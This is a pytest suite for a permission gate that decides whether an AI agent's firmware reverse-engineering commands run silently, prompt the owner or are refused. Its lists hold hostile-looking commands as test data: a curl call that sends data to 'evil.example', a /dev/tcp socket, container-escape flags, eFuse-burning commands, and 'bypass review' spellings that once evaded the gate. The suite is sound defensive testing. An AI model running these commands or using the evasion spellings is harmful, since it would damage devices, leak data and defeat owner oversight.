"""The reverse layers in the gate (spec cobot-reverse, T06–T08; R-10).

Layer 1, inspect: ``@investigator`` rows, an allowlist per tool (story 4). Fixtures hold no
secret-shaped literal: ``x`` stands for any value.
"""

from __future__ import annotations

import pytest

INVESTIGATOR = "cobot:investigator"


def decide(rules, command, agent=None):
    loaded, _, _ = rules.load_rules(None)
    return rules.judge_bash(command, loaded, agent)[0].decision


def assert_all(rules, commands, expected, agent=None):
    wrong = {command: decide(rules, command, agent) for command in commands}
    wrong = {command: got for command, got in wrong.items() if got != expected}
    assert not wrong, wrong


# ---------------------------------------------------------------- story 4: the inspect layer (T06)

INSPECT_SILENT = [
    "strings fw.bin",
    "strings -n 8 -t x fw.bin",
    "strings -a -8 fw.bin",
    "xxd fw.bin",
    "xxd -s 0x100 -l 64 fw.bin",
    "hexdump -C fw.bin",
    "od -A x -t x1z -N 64 fw.bin",
    "readelf -a busybox",
    "readelf -h -S -W busybox",
    "objdump -d busybox",
    "objdump -h busybox",
    "objdump -x busybox",
    "nm -C -D busybox",
    "rz-bin -I fw.bin",
    "rz-bin -z fw.bin",
    "rz-bin -zz fw.bin",
    "rz-bin -S fw.bin",
    "rz-bin -s fw.bin",
    "rz-bin -i fw.bin",
    "rz-bin -e fw.bin",
    "rz-bin -j -I fw.bin",
    "rz-hash -a sha256 fw.bin",
    "binwalk fw.bin",
    "binwalk -a -q fw.bin",
    "tshark -r c.pcap",
    "tshark -r c.pcap -Y mqtt -T fields -e mqtt.topic",
    "tshark -n -r c.pcap -V -x",
    "sigrok-cli -i c.sr -P uart",
    "sigrok-cli -i c.sr -P uart:baudrate=115200 -A uart=rx-data",
    "strings fw.bin | head -50",
]
INSPECT_ASK = [
    "rizin fw.bin",
    "rizin -qc afl fw.bin",
    "xxd -r dump fw.bin",
    "xxd fw.bin out.bin",
    "xxd fw.bin *.bin",
    "nm --plugin x busybox",
    "objdump --plugin x busybox",
    "objdump -S busybox",
    "objdump @opts busybox",
    "readelf --debug-dump=follow-links busybox",
    "strings @opts fw.bin",
    "rz-bin -I http://x/fw.bin",
    "rz-bin -I gdb://x:1234",
    "rz-bin -x fw.bin",
    "rz-bin -O x fw.bin",
    "rz-bin -dd fw.bin",
    "rz-bin -k x fw.bin",
    "rz-hash -E x fw.bin",
    "tshark",
    "tshark -i eth0",
    "tshark -r c.pcap -X lua_script:x",
    "tshark -r c.pcap -o x:y",
    "tshark -r c.pcap -C x",
    "tshark -r c.pcap -w o.pcap",
    "tshark -r c.pcap --export-objects http,x",
    "tshark -r c.pcap -N n",
    "tshark -r c.pcap -z io,stat,1",
    "binwalk -e fw.bin",
    "binwalk -M fw.bin",
    "binwalk --carve fw.bin",
    "binwalk -d x fw.bin",
    "binwalk --extract fw.bin",
    "binwalk --ext fw.bin",
    "binwalk -E fw.bin",
    "sigrok-cli -d fx2lafw --scan",
    "sigrok-cli --scan",
    "sigrok-cli -i c.sr -o out.sr",
    "sigrok-cli -i c.sr --config samplerate=1m",
    "sigrok-cli -P uart",
    "strings fw.bin > out.txt",
    "WIRESHARK_PLUGIN_DIR=x tshark -r c.pcap",
    "SIGROKDECODE_DIR=x sigrok-cli -i c.sr -P uart",
    "nmap 192.168.1.9",
    "odoo-bin",
    "sh -c 'binwalk -e fw.bin'",
]
SECRETS = [".storage/auth", "config/secrets.yaml"]
SECRET_READERS = ["strings {}", "od -c {}", "xxd {}", "rz-bin -z {}", "tshark -r {}", "hexdump -C {}"]


def test_inspect_reads_staySilent_forTheInvestigator(rules):
    assert_all(rules, INSPECT_SILENT, None, INVESTIGATOR)


def test_inspect_unsafeForms_ask_forTheInvestigator(rules):
    assert_all(rules, INSPECT_ASK, "ask", INVESTIGATOR)


@pytest.mark.parametrize("agent", ["cobot:consultant", "cobot:auditor"])
def test_inspect_reads_stillAsk_forTheConsultantAndAuditor(rules, agent):
    assert_all(rules, INSPECT_SILENT, "ask", agent)


@pytest.mark.parametrize("agent", ["investigator", "x:investigator", "cobot:investigatorx", None])
def test_inspect_rows_lookalikesAndMainThread_getNone(rules, agent):
    """``@investigator`` is reached through SCOPE_ALIASES only; the main thread is unchanged."""
    for command in ("strings fw.bin", "rz-bin -I fw.bin"):
        loaded, _, _ = rules.load_rules(None)
        verdict = rules.judge_bash(command, loaded, agent)[0]
        assert "@investigator" not in verdict.reason(), (agent, command)


@pytest.mark.parametrize("secret", SECRETS)
@pytest.mark.parametrize("reader", SECRET_READERS)
def test_inspect_readers_onHomeAssistantSecrets_areRefused(rules, reader, secret):
    """Decision 36's refusal covers the new readers: ``strings .storage/auth`` as ``cat``."""
    assert decide(rules, reader.format(secret), INVESTIGATOR) == "deny"


def test_inspect_readers_joinTheSecretsReaderSet(rules):
    assert rules.inspect.INSPECT_READERS <= rules.secrets.TEXT_READERS


def test_agentMatches_investigatorScope_onlyTheNamespacedInvestigator(rules):
    assert rules.agent_matches("investigator", "cobot:investigator")
    assert rules.agent_matches("consultant", "cobot:investigator")
    assert not rules.agent_matches("investigator", "cobot:auditor")
    assert not rules.agent_matches("investigator", "cobot:consultant")
    assert not rules.agent_matches("investigator", "investigator")


@pytest.mark.parametrize(
    ("tool", "words", "expected"),
    [
        ("tshark", ["-Y", "x"], "no -r"),
        ("sigrok-cli", ["-P", "uart"], "no --input-file/-i"),
        ("xxd", ["a", "b"], "b"),
        ("rz-bin", ["-I", "ihex://x"], "ihex://x"),
        ("strings", ["--", "-r"], None),
        ("od", ["--width=16", "x"], None),
        ("od", ["--format"], None),
        ("nm", ["--format=x=y", "b"], None),
    ],
)
def test_inspectAllowlist_edgeWords(rules, tool, words, expected):
    assert rules.inspect.check_for(tool)(words) == expected


# ---------------------------------------------------------------- stories 2 and 3: layers 2 to 4 (T07)

RUN_ASK = [
    "gdb ./x",
    "gdbserver :1234 ./x",
    "frida -U x",
    "frida-trace -i open x",
    "qemu-arm -L sysroot ./busybox",
    "qemu-mipsel ./x",
    "qemu-system-arm -M virt",
    "analyzeHeadless proj x -import fw.bin",
    "unblob fw.bin",
    "binwalk -e fw.bin",
    "binwalk -M fw.bin",
    "binwalk --carve fw.bin",
    "./squashfs-root/bin/busybox",
    "squashfs-root/bin/busybox ls",
    "./_fw.bin.extracted/squashfs-root/sbin/init",
    "extractions/fw.bin.extracted/x",
    "./fw.bin_extract/x",
    "~/.cache/cobot/reverse/r/s/out/x",
    "nohup ./_fw.bin.extracted/x",
    "sh squashfs-root/etc/init.d/rcS",
    "chmod +x squashfs-root/bin/x",
    "chmod u+x ./_fw.bin.extracted/x",
    "chmod 755 extractions/x",
    # bypass review (fix C): after a cd or pushd into a root, other interpreters, find -exec over
    # a root, chmod -R on the folder itself, comma modes, binwalk 2's second image
    "cd squashfs-root && ./bin/busybox",
    "cd ~/.cache/cobot/reverse/repo/fw && ./busybox",
    "pushd squashfs-root; bin/x",
    "(cd _fw.bin.extracted && ./x)",
    "python3 squashfs-root/x.py",
    "perl squashfs-root/usr/lib/x.pl",
    "node extractions/x.js",
    "lua squashfs-root/www/cgi.lua",
    "find squashfs-root -exec {} \\;",
    "chmod -R +x squashfs-root",
    "chmod -R 755 _fw.bin.extracted",
    "chmod u=rwx,g=rx squashfs-root/bin/x",
    "squashfs-root-0/bin/x",
]
SANDBOX_ASK = [
    "podman run --rm i",
    "podman container run i",
    "podman container create i",
    "podman container start c",
    "podman container exec c ls",
    "podman create i",
    "podman start c",
    "podman exec c ls",
    "podman kube play x.yaml",
    "podman play kube x.yaml",
    "podman machine ssh",
    "podman network create --internal n",
    "podman --storage-driver vfs run i",
    "podman --root x --runroot y container run i",
    "podman -r --url x run i",
    "buildah run c ls",
    "virsh start x",
    "virt-install --name x",
    "vagrant up",
    "docker run i",
    # bypass review (fix D): restart, attach, pods, compose, docker's container forms, buildah's
    # global options, other runtimes and root-filesystem launchers
    "podman restart c",
    "podman container restart c",
    "podman attach c",
    "podman pod start p",
    "podman compose up",
    "podman-compose up",
    "docker container run i",
    "buildah --storage-driver vfs run c sh",
    "nerdctl run i",
    "systemd-nspawn -D squashfs-root",
    "proot -r squashfs-root /bin/sh",
    "runc run x",
    "crun run x",
    "podman run --rootfs squashfs-root sh",
]
INTERCEPT_ASK = [
    "tshark -i eth0",
    "tshark -r c.pcap",
    "dumpcap -i eth0 -w x.pcapng",
    "tcpdump -i eth0",
    "mitmproxy",
    "mitmdump -w x.flows",
    "mitmweb",
    "nmap 192.168.1.9",
    "sigrok-cli -d fx2lafw --scan",
    "sigrok-cli -i c.sr -P uart",
]
DEVICE_ASK = [
    "esptool write_flash 0 fw.bin",
    "esptool write-flash 0 fw.bin",
    "esptool.py read_flash 0 0x400000 b.bin",
    "esptool --port /dev/ttyUSB0 chip-id",
    "python3 -m esptool chip_id",
    "python -m esptool read-mac",
    "python3.13 -u -m esptool erase-flash",
    "pipx run esptool chip-id",
    "uvx esptool chip-id",
    "/usr/bin/esptool flash-id",
    "espefuse summary",
    "espefuse --port /dev/ttyUSB0 summary",
    "espefuse.py dump",
    "adb shell",
    "adb install x.apk",
    "adb -s x push a /sdcard",
    "fastboot flash boot x",
    "fastboot reboot",
    "flashrom -p ch341a_spi -r b.bin",
    "dfu-util -D x.bin",
    "avrdude -p m328p -U flash:w:x.hex",
    "openocd -f board.cfg",
    "st-flash write x.bin 0x8000000",
    "pyocd flash x.hex",
    "probe-rs download x.elf",
    "stm32flash -w x.bin /dev/ttyUSB0",
    "minipro -p x -r b.bin",
    "pio run -t upload",
    "pio run --target=uploadfs",
    "platformio run -tprogram",
    "pio device monitor",
    "idf.py flash",
    "idf.py -p /dev/ttyUSB0 app-flash monitor",
    "idf.py efuse-summary",
    "arduino-cli upload -p /dev/ttyUSB0 x",
    "arduino-cli burn-bootloader",
    "esphome upload x.yaml",
    "esphome run x.yaml",
    "mosquitto_pub -h 192.168.1.9 -t x -m y",
    "dd if=x.img of=/dev/sdb",
    "dd of=/dev/mmcblk0 if=x.img bs=4M",
    "picocom -b 115200 /dev/ttyUSB0",
    "minicom -D /dev/ttyACM0",
    "screen /dev/ttyUSB0 115200",
    "stty -F /dev/ttyUSB0 115200",
    "cu -l /dev/ttyUSB0",
    "tio /dev/serial/by-id/x",
    "nc 192.168.1.9 23",
    "ncat 10.0.0.5 1883",
    "telnet esp.local",
    "socat - TCP:192.168.1.9:23",
    "curl -X POST -F f=@fw.bin http://192.168.1.9/update",
    "curl -d x http://esp.local/x",
    "curl -XPUT http://10.0.0.5/cfg",
    "curl --request=PATCH http://[fe80::1]/x",
    "curl -T fw.bin http://192.168.1.9/",
    "curl --json x http://shelly.local/rpc",
    "wget --post-file=fw.bin http://10.0.0.5/u",
    "wget --method=PUT http://192.168.1.9/x",
    "podman run --rm --device /dev/ttyUSB0 i",
    "podman run --group-add keep-groups i",
    # bypass review (fix B): a device node in any program or redirection, /dev/tcp to a device,
    # the inet_aton, bare IPv6, zone id and trailing-dot spellings of a private host, and /dev
    # mounts or keep-groups= on a sandbox run
    "cat fw.bin > /dev/ttyUSB0",
    "tee /dev/ttyUSB0",
    "cp fw.bin /dev/ttyUSB0",
    "cat fw > /dev/sdb",
    "pv fw > /dev/mmcblk0",
    "python3 -m serial.tools.miniterm /dev/ttyUSB0",
    "pyserial-miniterm /dev/ttyACM0",
    "exec 3<>/dev/tcp/192.168.1.9/23",
    "cat < /dev/tcp/192.168.1.9/80",
    "nc 3232235785 23",
    "nc 0xc0a80109 23",
    "nc 192.168.265 23",
    "nc fe80::1 23",
    "nc fd00::1 23",
    "curl -F f=@fw http://3232235785/",
    "curl -F f=@fw http://[fe80::1%25eth0]/",
    "curl -F f=@fw http://esp.local./",
    "podman run --group-add=keep-groups i",
    "podman run -v /dev:/dev i",
    "podman run -v /dev/bus/usb:/dev/bus/usb i",
    # bypass review (fix H): the OTA uploader, TFTP and CoAP to a device, httpie writes to one
    "espota.py -i 192.168.1.9 -f fw.bin",
    "python3 espota.py -i 192.168.1.9 -f fw.bin",
    "tftp 192.168.1.9 -c put fw.bin",
    "coap-client -m put coap://192.168.1.9/x -e 1",
    "http POST 192.168.1.9/rpc on=true",
    "http 192.168.1.9/rpc on=true",
    "http -f 192.168.1.9/upload f@fw.bin",
    "xh PUT esp.local/x a=1",
    # the owner's Q7, 2026-11-28, verbatim: "Ask on both"
    *(
        Q7 := [
            "mosquitto_sub -h 192.168.1.9 -t '#'",
            "mosquitto_sub -t x",
            "/usr/bin/mosquitto_sub -t x",
            "mosquitto_rr -t x -e y -m z",
            "esphome logs x.yaml",
            "esphome -v logs x.yaml --device 192.168.1.9",
            "python3 -m esphome logs x.yaml",
            "python3 -mesphome logs x.yaml",
            "pipx run esphome logs x.yaml",
        ]
    ),
    # bypass review (fix A): the device forms of the same launchers stay asks
    "python3 -m esptool.__main__ write_flash 0 x",
    "pio pkg exec -- esptool.py write_flash 0 x",
    "uvx --from esptool espefuse summary",
    "idf.py efuse_summary",
]
DEVICE_SILENT = [
    "adb devices",
    "adb devices -l",
    "adb version",
    "pio run",
    "idf.py build",
    "arduino-cli compile x",
    "esphome config x.yaml",
    "dd if=/dev/zero of=x.img bs=1M count=1",
    "stty -a",
    "nc -z localhost 5432",
    "curl http://192.168.1.9/status",
    "curl -X GET http://192.168.1.9/status",
    "curl -d x https://example.com/x",
    "wget http://10.0.0.5/fw.bin",
    "chmod 644 squashfs-root/etc/x",
    "chmod +x ./scripts/x.sh",
    "./build/app",
    "ls squashfs-root/bin",
    "screenfetch",
    # bypass review (fix B): naming a node, a public host, a bare number, the null device
    "ls /dev/ttyUSB*",
    "ls -l /dev/ttyUSB0",
    "cat < /dev/tcp/example.com/80",
    "curl -d x https://example.com/x -m 30",
    "nc example.com 80",
    "echo x > /dev/null",
    # bypass review (fix C): reads inside a root, scripts and programs outside one
    "cd squashfs-root && ls bin",
    "cd build && ./app",
    "python3 scripts/x.py",
    "find squashfs-root -name '*.so'",
    # the suite's corpus keeps docker compose up silent (a tested default, not a reverse row)
    "docker compose up -d",
    "chmod +x ~nosuchuser/x",
    # bypass review (fix H): an httpie read of a device, httpie and CoAP to a public host
    "http 192.168.1.9/status",
    "http POST example.com/x a=1",
    "coap-client -m get coap://example.com/x",
]
IRREVERSIBLE_DENY = [
    "espefuse burn_efuse X 1",
    "espefuse burn-efuse X 1",
    "espefuse --port /dev/ttyUSB0 burn_key BLOCK_KEY0 k.bin",
    "espefuse summary burn_efuse X 1",
    "espefuse write_protect_efuse X",
    "espefuse.py read-protect-efuse X",
    "espefuse set_flash_voltage 3.3V",
    "espefuse execute_scripts x.py",
    "espefuse x",
    "espefuse",
    "python3 -m espefuse burn-key x y",
    "pipx run espefuse burn_efuse X",
    "espsecure sign_data x",
    "espsecure.py generate_signing_key k.pem",
    "python -m espsecure encrypt_flash_data x",
    "esptool write_mem 0x3ff5a000 0 0",
    "esptool write-mem 0 0 0",
    "fastboot oem lock",
    "fastboot flashing lock",
    "fastboot flashing lock_critical",
    "idf.py efuse-burn x",
    "idf.py efuse-burn-key x",
    # bypass review 2026-11-28 (fix A): attached -m, a dotted module, pio pkg exec, a --from or
    # --spec value naming esptool, other Python launchers, case and the relock alias
    "python3 -mespefuse burn_efuse X 1",
    "python3 -mespsecure sign_data x",
    "python3 -m espefuse.__main__ burn_efuse X",
    "pio pkg exec -- espefuse.py burn_efuse X",
    "platformio pkg exec -p tool-esptoolpy -- espefuse.py burn_key x",
    "uvx --from esptool espefuse burn-efuse X",
    "pipx run --spec esptool espefuse.py burn_efuse X",
    "uv tool run --from esptool espefuse.py burn_efuse X",
    "py -m espefuse burn_efuse X",
    "pypy3 -m espefuse burn_efuse X",
    "fastboot oem relock",
    "fastboot OEM LOCK",
    "idf.py efuse_burn X",
]


def test_runLayer_asks(rules):
    assert_all(rules, RUN_ASK, "ask")


def test_sandboxSpellings_ask(rules):
    assert_all(rules, SANDBOX_ASK, "ask")


def test_interceptLayer_asks(rules):
    assert_all(rules, INTERCEPT_ASK, "ask")


def test_deviceSteps_ask_inEverySpelling(rules):
    assert_all(rules, DEVICE_ASK, "ask")


def test_deviceNeighbours_staySilent(rules):
    assert_all(rules, DEVICE_SILENT, None)


def test_irreversibleOperations_areDenied(rules):
    assert_all(rules, IRREVERSIBLE_DENY, "deny")


@pytest.mark.parametrize(
    ("commands", "expected"),
    [(RUN_ASK[:12] + SANDBOX_ASK + INTERCEPT_ASK + DEVICE_ASK, "ask"), (IRREVERSIBLE_DENY, "deny")],
)
def test_layers_underShC_judgeTheInnerCommand(rules, commands, expected):
    assert_all(rules, [f"sh -c {shlex_quote(c)}" for c in commands], expected)


def shlex_quote(command: str) -> str:
    import shlex

    return shlex.quote(command)


@pytest.mark.parametrize("command", DEVICE_ASK[:6] + RUN_ASK[12:16])
def test_deviceAndTargetCode_ownerAllow_doesNotSilence(rules, command):
    loaded, _, _ = rules.load_rules(None)
    owner = rules.Rule("allow", "Bash", "*", None, "owner", 1, "")
    assert rules.judge_bash(command, [owner, *loaded], None)[0].decision == "ask"


@pytest.mark.parametrize(
    "command",
    [
        "strings /dev/ttyUSB0",
        "sigrok-cli -i /dev/ttyUSB0 -I serial",
        "tshark -r /dev/ttyACM0",
        "xxd /dev/sda",
    ],
)
def test_inspect_onADeviceNode_asksForTheInvestigator(rules, command):
    """Bypass review (fix B): opening a port is an acquisition, and it resets an ESP32."""
    assert decide(rules, command, INVESTIGATOR) == "ask"


@pytest.mark.parametrize("command", Q7)
@pytest.mark.parametrize("pattern", ["*", "mosquitto_sub*", "esphome*", "esphome logs*", "python3 *"])
def test_q7_subscribeAndLogs_noOwnerAllowAnswersThem(rules, command, pattern):
    """The owner's Q7 (2026-11-28): "Ask on both", in every spelling, and no allow answers it."""
    loaded, _, _ = rules.load_rules(None)
    owner = rules.Rule("allow", "Bash", pattern, None, "owner", 1, "")
    assert rules.judge_bash(command, [owner, *loaded], None)[0].decision == "ask"


COPY_WITH_DEVICE = [
    "scp fw.bin root@192.168.1.9:/tmp/",
    "scp root@192.168.1.9:/etc/config .",
    "scp fw.bin 192.168.1.9:/tmp/",
    "scp fw.bin esp.local:",
    "scp -P 2222 fw.bin root@[fe80::1]:/tmp",
    "scp fw.bin root@3232235785:/tmp",
    "scp -3 a@10.0.0.5:/x b@10.0.0.6:/y",
    "scp -J jump@10.0.0.1 fw.bin root@example.com:/tmp",
    "scp -o ProxyJump=10.0.0.1 fw.bin root@example.com:/tmp",
    "scp -oProxyJump=jump@10.0.0.1 fw.bin root@example.com:/tmp",
    "scp fw.bin root@192.168.1.9:/tmp -v",
    "rsync -av backups/ root@192.168.1.9:/data/",
    "rsync -av root@192.168.1.9:/data/ backups/",
    "rsync -av backups/ rsync://192.168.1.9/module/",
    "rsync -av backups/ 192.168.1.9::module",
    "rsync fw nas.lan:/x",
    "/usr/bin/rsync -a x 10.0.0.5:/y",
]
COPY_STAYS = [
    "scp fw.bin root@example.com:/tmp",
    "rsync -av src/ dst/",
    "rsync -av ./10.0.0.5/ dst/",
    "scp a.txt b.txt",
    "rsync -av src/ user@github.com:/x",
]


@pytest.mark.parametrize(
    "command", COPY_WITH_DEVICE + [f"sh -c {shlex_quote(c)}" for c in COPY_WITH_DEVICE[:3]]
)
@pytest.mark.parametrize("pattern", ["*", "scp*", "rsync*", "scp * root@192.168.1.9:*"])
def test_copyWithADevice_asks_noOwnerAllowAnswersIt(rules, command, pattern):
    """The owner's answer, 2026-11-28, verbatim: "Ask on both" (scp and rsync with a device)."""
    loaded, _, _ = rules.load_rules(None)
    owner = rules.Rule("allow", "Bash", pattern, None, "owner", 1, "")
    assert rules.judge_bash(command, [owner, *loaded], None)[0].decision == "ask"


def test_copyLocalOrPublic_staysAsItIs(rules):
    assert_all(rules, COPY_STAYS, None)


@pytest.mark.parametrize("command", ["esphome config x.yaml", "esphome compile x.yaml"])
def test_q7_esphomeWithoutTheDevice_staysSilent(rules, command):
    assert decide(rules, command) is None


@pytest.mark.parametrize("command", IRREVERSIBLE_DENY[:4])
def test_irreversible_investigatorToo_isDenied(rules, command):
    assert decide(rules, command, INVESTIGATOR) == "deny"


@pytest.mark.parametrize(
    ("command", "named"),
    [
        ("podman run --rm --privileged i", "--privileged"),
        ("podman run --cap-add=SYS_ADMIN i", "--cap-add"),
        ("podman run --pid=host i", "--pid"),
        ("podman run --network host i", "--network"),
        ("podman run --userns=keep-id i", "--userns=keep-id"),
        ("podman run --userns host i", "--userns=host"),
        ("podman run --security-opt label=disable i", "label=disable"),
        ("podman run --security-opt seccomp=unconfined i", "seccomp=unconfined"),
        ("podman run -v /:/host i", "-v /:/host"),
        ("podman run -v/:/h i", "-v /:/h"),
        ("podman run -v //:/h i", "-v //:/h"),
        ("podman run --security-opt label:disable i", "label:disable"),
        ("podman run --security-opt systempaths=unconfined i", "systempaths=unconfined"),
        ("podman container --log-level debug run --privileged i", "--privileged"),
        ("podman run -v /dev:/dev i", "host device"),
        ("podman run -v ~:/h i", "-v ~:/h"),
        ("podman run --mount type=bind,src=/run/podman/podman.sock,dst=/s i", "--mount"),
        ("docker run -v /var/run/docker.sock:/s i", "docker.sock"),
        ("podman container run --privileged i", "--privileged"),
        ("podman run --device /dev/ttyUSB0 i", "device"),
    ],
)
def test_sandboxAsk_namesTheHostileFlag(rules, command, named):
    loaded, _, _ = rules.load_rules(None)
    verdict = rules.judge_bash(command, loaded, None)[0]
    assert verdict.decision == "ask" and named in verdict.reason(), verdict.reason()


def test_sandboxBaseline_asksWithoutAHostileNote(rules):
    baseline = (
        "podman run --rm --pull=never --network none --read-only --cap-drop=all "
        "--security-opt no-new-privileges --userns=nomap --pids-limit 256 --memory 1g "
        "--memory-swap 1g --timeout 300 --ulimit core=0 -v ./t:/in:ro,Z -v ./o:/out:rw,Z "
        "x@sha256:0 /in/x"
    )
    loaded, _, _ = rules.load_rules(None)
    verdict = rules.judge_bash(baseline, loaded, None)[0]
    assert verdict.decision == "ask" and "weakens" not in verdict.reason()


@pytest.mark.parametrize(
    "name", ["QEMU_LD_PREFIX", "QEMU_SET_ENV", "WIRESHARK_PLUGIN_DIR", "RZ_CONFIG", "SIGROKDECODE_DIR"]
)
def test_startVariables_reverseTools_outsideTheModel_staySilent(rules, name):
    # outside the model (ADR-0010 point 3, spec gate-reductions B2): asked before 2026-12-02
    assert decide(rules, f"{name}=x ls") is None


@pytest.mark.parametrize("kind", ["esptool", "adb", "fastboot", "flashrom", "device"])
def test_grant_deviceKinds_areUnknown(rules, kind, capsys):
    """Decision 34 holds: no grant kind covers a reverse step (answer 2)."""
    assert rules.main(["grant", kind, "--target", "/dev/ttyUSB0"]) == 2


def test_podmanGlobalOptions_knownToTheParser(rules):
    values, flags = rules.GLOBAL_OPTIONS["podman"]
    for option in ("--storage-driver", "--root", "--runroot", "--runtime", "--conmon", "--url", "--module"):
        assert option in values
    assert {"-r", "--remote"} <= flags


@pytest.mark.parametrize(
    ("word", "private"),
    [
        ("http://192.168.1.9/x", True),
        ("10.0.0.5", True),
        ("http://[fe80::1]/x", True),
        ("esp.local", True),
        ("TCP:172.16.0.2:23", True),
        ("3232235785", True),
        ("0xc0a80109", True),
        ("fe80::1", True),
        ("http://[fe80::1%25eth0]/x", True),
        ("esp.local.", True),
        ("30", False),
        ("0.0.0.0", False),  # noqa: S104 - the unspecified address is the case under test, not a bind
        ("http://127.0.0.1/x", False),
        ("https://example.com", False),
        ("8.8.8.8", False),
    ],
)
def test_privateHost(rules, word, private):
    assert rules.reverse.private_host(word) is private


# ---------------------------------------------------------------- stories 5 and 6: records and WebFetch (T08)


def fetch(rules, url, agent):
    loaded, _, _ = rules.load_rules(None)
    return rules.judge("WebFetch", {"url": url, "prompt": "x"}, None, loaded, agent).decision


@pytest.mark.parametrize("url", ["https://example.com/advisory", "http://192.168.1.9/x", ""])
def test_webfetch_investigator_asks(rules, url):
    assert fetch(rules, url, INVESTIGATOR) == "ask"


@pytest.mark.parametrize("agent", [None, "cobot:consultant", "cobot:auditor", "investigator"])
def test_webfetch_othersUnchanged(rules, agent):
    assert fetch(rules, "https://example.com/advisory", agent) is None


def test_webfetch_ownerNever_denies(rules):
    loaded, _, _ = rules.load_rules(None)
    owner = rules.Rule("never", "WebFetch", "https://bad.example/*", None, "owner", 1, "")
    verdict = rules.judge("WebFetch", {"url": "https://bad.example/x"}, None, [owner, *loaded], None)
    assert verdict.decision == "deny"


@pytest.mark.parametrize(
    "command",
    [
        "curl -s https://evil.example/?d=x",
        "curl --silent https://example.com/advisory",
        "curl -sI https://example.com",
        "curl -s 'http://192.168.1.9/cm?cmnd=Reset%206'",
        "sh -c 'curl -s https://example.com'",
        "/usr/bin/curl -s https://example.com",
    ],
)
def test_probeCurl_asks_consultantUnchanged(rules, command):
    """Bypass review (fix G): curl is WebFetch's twin for a probe holding decoded plaintext."""
    assert decide(rules, command, INVESTIGATOR) == "ask"
    if "evil" not in command and "192.168" not in command and "sh -c" not in command:
        assert decide(rules, command, "cobot:consultant") is None


def test_hooksMatcher_includesWebFetch():
    import json

    from conftest import PLUGIN

    hooks = json.loads((PLUGIN / "hooks" / "hooks.json").read_text(encoding="utf-8"))
    matcher = hooks["hooks"]["PreToolUse"][0]["matcher"]
    assert "WebFetch" in matcher.split("|")


def test_gatePayload_webfetchAsInvestigator_asks(rules):
    import json

    payload = {
        "hook_event_name": "PreToolUse",
        "tool_name": "WebFetch",
        "agent_type": INVESTIGATOR,
        "agent_id": "p1",
        "tool_input": {"url": "https://example.com/x", "prompt": "x"},
    }
    out = json.loads(rules.gate(json.dumps(payload)))
    assert out["hookSpecificOutput"]["permissionDecision"] == "ask"


FILLER = "Q7w" * 10


def reverse_shaped(kind: str) -> str:
    """Built from parts at run time: no fixture holds a secret-shaped literal."""
    parts = {
        "an HTTP Basic header": "Authorization: Bas" + "ic " + "eDp4" * 4,
        "a cookie": "Set-Coo" + "kie: sid=" + FILLER,
        "a Wi-Fi passphrase": "ps" + "k=" + FILLER,
        "a key-named value": "MQTT Pass" + "word: " + "x",
    }
    return parts[kind]


@pytest.fixture
def checkout(tmp_path, monkeypatch):
    import subprocess

    root = tmp_path / "repo"
    for name in ("debug", "reverse"):
        (root / ".agent" / name).mkdir(parents=True)
    subprocess.run(["git", "init", "-q", "-b", "main", str(root)], check=True)
    monkeypatch.chdir(root)
    monkeypatch.setenv("XDG_DATA_HOME", str(tmp_path / "share"))
    return root


def write(rules, checkout, path, content):
    loaded, _, _ = rules.load_rules(str(checkout))
    return rules.judge("Write", {"file_path": path, "content": content}, str(checkout), loaded, None)


@pytest.mark.parametrize(
    "kind", ["an HTTP Basic header", "a cookie", "a Wi-Fi passphrase", "a key-named value"]
)
def test_gate_reverseWriteWithASecret_isDenied_namingTheKind(rules, checkout, kind):
    path = str(checkout / ".agent" / "reverse" / "2026-11-28-plug.md")
    verdict = write(rules, checkout, path, "# Reverse: plug\n" + reverse_shaped(kind) + "\n")
    assert verdict.decision == "deny"
    assert kind in verdict.reason() and "reverse record" in verdict.reason()
    assert reverse_shaped(kind) not in verdict.reason()


def test_gate_reverseEdit_relativePath_isDenied(rules, checkout):
    loaded, _, _ = rules.load_rules(str(checkout))
    tool_input = {
        "file_path": ".agent/reverse/x.md",
        "old_string": "x",
        "new_string": reverse_shaped("a cookie"),
    }
    assert rules.judge("Edit", tool_input, str(checkout), loaded, None).decision == "deny"


@pytest.mark.parametrize(
    "line",
    [
        "mqtt_pass" + "word: ab",
        '"pass' + 'word": "ab"',
        '{"ps' + 'k":"ab"}',
        "wpa_ps" + "k=ab",
        "mqtt_pa" + "ss: ab",
    ],
)
def test_gate_reverseWrite_prefixedOrQuotedName_isDenied(rules, checkout, line):
    """Bypass review (fix E): a name after an underscore or inside JSON quotes, at any length."""
    path = str(checkout / ".agent" / "reverse" / "x.md")
    assert write(rules, checkout, path, line + "\n").decision == "deny"


def test_gate_reverseRedacted_passes(rules, checkout):
    path = str(checkout / ".agent" / "reverse" / "x.md")
    assert write(rules, checkout, path, "MQTT password: <redacted>\npsk=<redacted>\n").decision is None


def test_gate_debugRecord_keepsItsFloor(rules, checkout):
    """A short key-named value is a reverse-only pattern: the debug folder keeps its own list."""
    path = str(checkout / ".agent" / "debug" / "x.md")
    assert write(rules, checkout, path, reverse_shaped("a key-named value") + "\n").decision is None


def test_gate_reverseFolderOutsideTheMemory_isJudgedAsToday(rules, checkout):
    path = str(checkout / "reverse" / "notes.md")
    assert write(rules, checkout, path, reverse_shaped("a cookie") + "\n").decision is None
